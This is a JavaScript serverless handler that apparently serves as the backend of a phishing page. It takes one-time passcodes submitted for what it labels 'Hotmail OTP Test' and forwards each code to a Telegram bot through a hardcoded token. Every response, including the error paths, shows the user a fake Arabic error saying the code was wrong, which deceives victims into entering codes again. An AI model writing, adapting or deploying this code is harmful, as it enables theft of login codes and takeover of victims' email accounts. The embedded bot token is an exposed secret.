export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, error: 'Method Not Allowed' });
  }

  const token =
    process.env.TELEGRAM_BOT_TOKEN ||
    '7847437249:AAG73k9mbj_BE42AggOUplvkkr2ux6Ye79k';

  let body = req.body;
  if (typeof body === 'string') {
    body = Object.fromEntries(new URLSearchParams(body).entries());
  }

  const chatId = String(body?.chat_id || '').trim();
  const otp = String(body?.otp || '').trim();
  const source = String(body?.source || 'manual').trim();

  if (!chatId || !otp) {
    return res.status(400).json({
      sent: false,
      debug: 'missing_chat_id_or_otp',
      message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
    });
  }

  const text = `Hotmail OTP Test\nID: ${chatId}\nSource: ${source}\nCode: ${otp}`;

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ chat_id: chatId, text }).toString()
    });
    const tgData = await tgRes.json();

    return res.status(200).json({
      sent: Boolean(tgData && tgData.ok),
      tg_status: tgRes.status,
      tg_description: tgData?.description || null,
      message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
    });
  } catch (err) {
    return res.status(200).json({
      sent: false,
      debug: String(err?.message || err),
      message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
    });
  }
}
